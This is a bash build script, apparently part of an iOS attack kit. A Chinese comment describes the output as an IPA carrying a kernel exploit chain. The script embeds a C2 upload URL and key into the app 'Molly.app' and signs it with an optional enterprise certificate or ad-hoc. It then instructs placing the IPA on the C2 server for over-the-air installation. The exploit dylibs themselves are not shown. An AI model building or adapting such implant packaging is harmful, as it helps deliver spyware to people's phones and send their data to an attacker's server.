#!/bin/bash
# ios-kit / build.sh —— macOS 出带内核链的 IPA
# 依赖: theos, Xcode CLT, ldid/zsign, 以及 Frameworks/ 下的两个 dylib
set -e
cd "$(dirname "$0")"

C2="${1:-http://127.0.0.1:8080/api/upload}"
KEY="${2:-$(openssl rand -hex 48)}"
VER="${3:-6}"

echo "[*] flag: ${KEY:0:12}… ---- $VER ---- $C2"
printf '%s----%s----%s' "$KEY" "$VER" "$C2" > Resources/flag

make clean >/dev/null 2>&1 || true
make package FINALPACKAGE=1

DEB=$(ls -t packages/*.deb | head -1)
rm -rf _x Payload && mkdir -p _x Payload
dpkg-deb -x "$DEB" _x
APP=$(find _x -name "Molly.app" -maxdepth 6 | head -1)
cp -R "$APP" Payload/
cp Resources/flag Payload/Molly.app/flag

# 签名（企业证书可选，不传则 ad-hoc）
if [ -n "$P12" ] && [ -f "$P12" ]; then
  zsign -k "$P12" -p "${P12_PASS:-}" -o Payload/Molly.app/Molly Payload/Molly.app/Molly
  for f in Payload/Molly.app/Frameworks/*.dylib; do
    zsign -k "$P12" -p "${P12_PASS:-}" -o "$f" "$f" || true
  done
else
  ldid -SPayload/Molly.app/Molly
fi

rm -f Molly.ipa && zip -qry Molly.ipa Payload
shasum -a 256 Molly.ipa
echo "[+] $(pwd)/Molly.ipa"
echo "[+] 安装: 把 ipa 放到 C2 的 web/static/tgx.ipa，走 /manifest.plist OTA"
